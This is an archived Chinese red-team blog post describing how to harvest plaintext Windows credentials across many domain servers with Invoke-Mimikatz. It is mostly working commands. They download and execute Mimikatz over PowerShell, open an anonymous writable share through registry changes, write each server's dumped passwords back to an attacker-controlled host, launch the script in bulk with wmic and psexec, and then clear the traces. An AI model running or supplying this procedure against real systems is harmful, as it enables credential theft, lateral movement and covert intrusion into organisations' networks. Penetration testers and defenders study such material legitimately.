---
title: 使用Invoke-Mimikatz.ps1批量获取windows密码
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Get_Passwords_with_Invoke-Mimikatz.html
published_at: '2015-09-28'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- mimikatz
- 密码
summary: 通常可以使用以下方式获取登陆windows的密码：1powershell "IEX (New-Object Net.WebClient).DownloadString('http://dwz.cn/1OropX'); Invoke-Mimikatz
  -DumpCreds" 通常在域渗透的时候，我们可能想要获得更多的密码...
license: 版权归原作者所有
content_hash: sha256:3ac1eea0fb610b270879b46e98f39b6519ff809bc714d4fab69e358f270c55e3
---

> **原文标题**：使用Invoke-Mimikatz.ps1批量获取windows密码
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Get_Passwords_with_Invoke-Mimikatz.html>
> **发布日期**：2015-09-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

通常可以使用以下方式获取登陆windows的密码：

```nginx
powershell "IEX (New-Object Net.WebClient).DownloadString('http://dwz.cn/1OropX'); Invoke-Mimikatz -DumpCreds"
```

通常在域渗透的时候，我们可能想要获得更多的密码，针对server08以后的服务器获取ntds.dit的hash以后还不一定能破解出来,所以可以通过Mimikatz来获取明文密码，但是一台一台登陆去获取会很慢且不方便，所以这里介绍一个批量的方法：

**1.创建共享文件夹：**

```stata
cd\
mkdir open
net share open=C:\open /grant:everyone,full
icacls C:\open\ /grant Everyone:(OI)(CI)F /t
```

修改注册表

```taggerscript
reg change HKLM\System\CurrentControlSet\services\LanmanServer\Parameters NullSessionShares REG_MULTI_SZ open
reg change HKLM\System\CurrentControlSet\Control\Lsa "EveryoneIncludesAnonymous" 1
```

修改共享目录到open。

**2.在共享目录添加下列文件：**

- 1）执行脚本powershellme.cmd，脚本内容：

```taggerscript
powershell "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.11:8080/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds > \\192.168.1.11\open\%COMPUTERNAME%.txt 2>&1
ip是设置共享的主机ip地址。
```

- 2）[Invoke-Mimikatz.ps1](https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1)
- 3）[mongoose](https://www.cesanta.com/mongoose)
- 4）服务器列表serverlist.txt，换行分割。

**3.运行mongoose，默认开启端口8080**

**4.执行wmic：**

```crmsh
wmic /node:@serverlist.txt process call create "\\192.168.1.11\open\powershellme.cmd"
```

带凭证：

```crmsh
wmic /node:@serverlist.txt /user:PROJECTMENTOR\evi1cg /password:123 process call create "\\192.168.1.11\open\powershellme.cmd"
```

**5.在共享目录看各个服务器的密码吧。**

**6.清除记录：**

- 1）关掉mongoose,并删除
- 2）net share open /delete
- 3）删除共享目录及文件
- 4）修改注册表

> PS:可以使用如下命令开启PowerShell remoting：
>
> ```stylus
> psexec @serverlist.txt -u [admin account name] -p [admin account password] -h -d powershell.exe "enable-psremoting -force"
> ```
